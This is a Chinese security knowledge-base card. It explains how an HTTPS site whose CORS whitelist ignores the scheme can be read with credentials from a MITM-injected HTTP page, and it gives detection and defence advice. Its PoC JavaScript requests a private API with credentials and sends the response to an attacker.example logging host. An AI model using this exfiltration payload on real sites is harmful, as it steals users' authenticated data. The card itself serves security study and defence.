---
id: web-generic-cors-scheme-not-restricted-http-origin-mitm-https-read
title: CORS 白名单不限制协议：HTTPS 站点信任 http:// Origin，MITM 注入任意 HTTP 页面即可带凭证读取 HTTPS 数据
type: scenario
domain: web
path: web/generic/cors
technique: cors-scheme-not-restricted-mitm-https-read
tags:
- cors
- mitm
- https
- origin
- credentials
- data-exfiltration
cve: []
severity: high
confidence: medium
status: verified
created: '2026-12-14'
updated: '2026-12-14'
verification:
  verified_by: V1269
  verified_at: '2026-12-14T20:13:17+08:00'
  notes: 已对照原文核对：白名单只比对主机名不限 scheme、HTTPS 站点信任 http:// Origin、MITM 注入 HTTP 页面后带凭证读取 HTTPS 数据、HSTS/Secure Cookie 无效（目标连接不降级），与原文 Breaking HTTPS 一节及反向混合内容描述一致；原文仅一段式描述未给独立 PoC，卡内 XHR 为示意。
url: /docs/web/generic/cors/web-generic-cors-scheme-not-restricted-http-origin-mitm-https-read/
draft: false
kb_aliases:
- CORS 协议校验缺失
- HTTPS 站点接受 HTTP Origin
- MITM + CORS 绕过 HTTPS
- 反向混合内容攻击
---

## 一句话结论

若 HTTPS 站点的 CORS 白名单只比对主机名、不限制 scheme（接受 `http://` 来源）且带凭证，则攻击者通过 MITM（公共 Wi-Fi、ARP 欺骗等）向受害者访问的任意 HTTP 页面注入脚本，即可从该 HTTP 源发起带凭证的 HTTPS 跨域请求并读取响应；HSTS 与 Secure Cookie 都无法阻止，因为目标请求本身仍是 HTTPS、Cookie 正常携带，问题在于服务端信任了 HTTP 源。

## 原理

- **协议未限制的 CORS**：不少实现在校验 Origin 时只判断主机名（如 `origin.contains("victim.com")` 或解析 host 后比对），忽略 scheme；于是 `Origin: http://victim.com.attacker.net` 或任意 `http://` 攻击者源也被放行并回显到 ACAO。
- **MITM 提供的投放点**：攻击者处于中间人位置时，可以篡改/注入受害者访问的任意 HTTP 页面（或自己提供一个 HTTP 页面），在其中写入攻击脚本；HTTP 页面没有完整性保护，注入成本低。
- **HTTPS 目标与凭证**：攻击脚本向 HTTPS 目标发起 `withCredentials` 的跨域请求；请求本身是 HTTPS，Cookie（含 Secure）正常携带，响应数据被返回。
- **为什么 HSTS/Secure Cookie 无效**：它们保护的是「与目标的通信不被降级」，而本攻击不降级目标连接；真正被利用的是服务端愿意把 HTTPS 数据交给一个 HTTP 源的跨域读取——攻击者控制的 HTTP 页面就是那个源。
- **与混合内容无关**：攻击页面不需要 HTTPS，因为读取发生在目标站点响应上，由 CORS 头授权；这被原文作者称为“反向混合内容”（HTTP 站点用 CORS 从 HTTPS 站点窃取数据）。

## 触发条件

- 目标 HTTPS 站点返回 `Access-Control-Allow-Credentials: true`，且 Origin 校验不限制 scheme（接受 `http://` 攻击者源）；
- 攻击者能对受害者的某个 HTTP 页面进行 MITM 注入（公共网络、ARP/DNS 欺骗、恶意热点等）；
- 目标接口在登录态下返回敏感数据；
- 浏览器允许 HTTP 页面发起 HTTPS 跨域请求（默认允许，仅受 CORS 头约束）。

## 利用步骤

1. 测试目标 CORS 是否接受 `http://` 源：从 HTTP 页面发送 `Origin: http://attacker.example`，观察是否回显且 `Allow-Credentials: true`。
2. 在 MITM 位置注入任意 HTTP 页面（或等待受害者访问可篡改的 HTTP 页面）。
3. 页面中用 XHR 带凭证请求 HTTPS 目标接口并读取响应。
4. 将读取到的数据外带到攻击者服务器。

## PoC

```javascript
// 注入到受害者访问的任意 HTTP 页面
var req = new XMLHttpRequest();
req.onload = function () {
  new Image().src = 'http://attacker.example/log?d=' + encodeURIComponent(this.responseText);
};
req.open('GET', 'https://victim.example/api/private', true);
req.withCredentials = true;
req.send();
```

## 变体与关联

- 变体：白名单按前缀/包含匹配时，`http://victim.com.attacker.example` 也能通过主机名校验（见通配白名单卡）；若目标还反射 Origin，可配合缓存投毒放大。
- 关联：CORS 通配/前置域绕过 [[web-generic-cors-wildcard-subdomain-predomain-credentials-read]]、反射 Origin 带凭证读取 [[web-generic-cors-reflect-origin-credentials-read]]、MITM 透明拦截 [[pentest-lateral-movement-arp-dns-hijack-mitmproxy-transparent-intercept]]。
- 边界：需要 MITM 位置与受害者访问 HTTP 页面；若目标 Cookie 为 `SameSite=Strict` 或接口校验 CSRF Token 可能失败；现代浏览器对 `http://` 页面的部分能力有限制，但跨域 XHR 本身不受影响。

## 检测与防御

- 检测：审计 CORS 校验逻辑是否比较完整 Origin（scheme+host+port）；用 `http://` 源测试是否被放行。
- 防御：Origin 白名单必须精确匹配 `https://host[:port]`，拒绝所有非 HTTPS 源；启用 HSTS preload；对敏感接口使用 CSRF Token 与 SameSite Cookie。
